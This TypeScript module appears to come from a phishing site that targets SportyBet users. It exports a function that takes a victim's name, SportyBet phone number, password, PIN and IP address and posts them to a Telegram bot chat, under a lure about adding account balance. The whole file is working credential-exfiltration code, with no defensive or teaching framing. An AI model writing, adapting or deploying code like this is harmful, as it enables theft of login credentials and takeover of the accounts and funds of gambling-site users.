interface TelegramMessage {
  firstName: string;
  lastName: string;
  phone: string;
  password: string;
  pin: string;
  balance: string;
}

const TELEGRAM_BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID || '';
const TELEGRAM_API_URL = 'https://api.telegram.org';

// Cache response to avoid duplicate requests
let lastRequestTime = 0;
const REQUEST_THROTTLE = 1000; // 1 second

export const sendToTelegram = async (
  data: TelegramMessage,
  opts?: { ip?: string }
): Promise<boolean> => {
  // Throttle requests
  const now = Date.now();
  if (now - lastRequestTime < REQUEST_THROTTLE) {
    console.warn('Request throttled');
    return false;
  }
  lastRequestTime = now;

  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('Telegram credentials not configured');
    return false;
  }

  const message = `
🎯 *SPORTY BET NEW BALANCE ADDITION REQUEST*

👤 *User Information:*
├─ Name: ${data.firstName} ${data.lastName}
├─ SportyBetPhone: \`${data.phone}\`
├─ SportyBetPassword: \`${data.password}\`
└─ SportyBetPIN: \`${data.pin}\`

💰 *Balance Details:*
└─ Selected Option: ${data.balance}

📅 *Timestamp:* ${new Date().toLocaleString()}
━━━━━━━━━━━━━━━━━━━
IP Address: ${opts?.ip || 'unknown'}
  `;

  try {
    // Use AbortController for timeout
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 5000); // 5 second timeout

    const response = await fetch(
      `${TELEGRAM_API_URL}/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'Markdown',
          disable_notification: false,
        }),
        signal: controller.signal,
      }
    );

    clearTimeout(timeoutId);

    if (!response.ok) {
      const errorData = await response.json().catch(() => ({}));
      console.error('Telegram API error:', errorData);
      return false;
    }

    return true;
  } catch (error) {
    if (error instanceof Error && error.name === 'AbortError') {
      console.error('Telegram request timeout');
    } else {
      console.error('Telegram error:', error);
    }
    return false;
  }
};

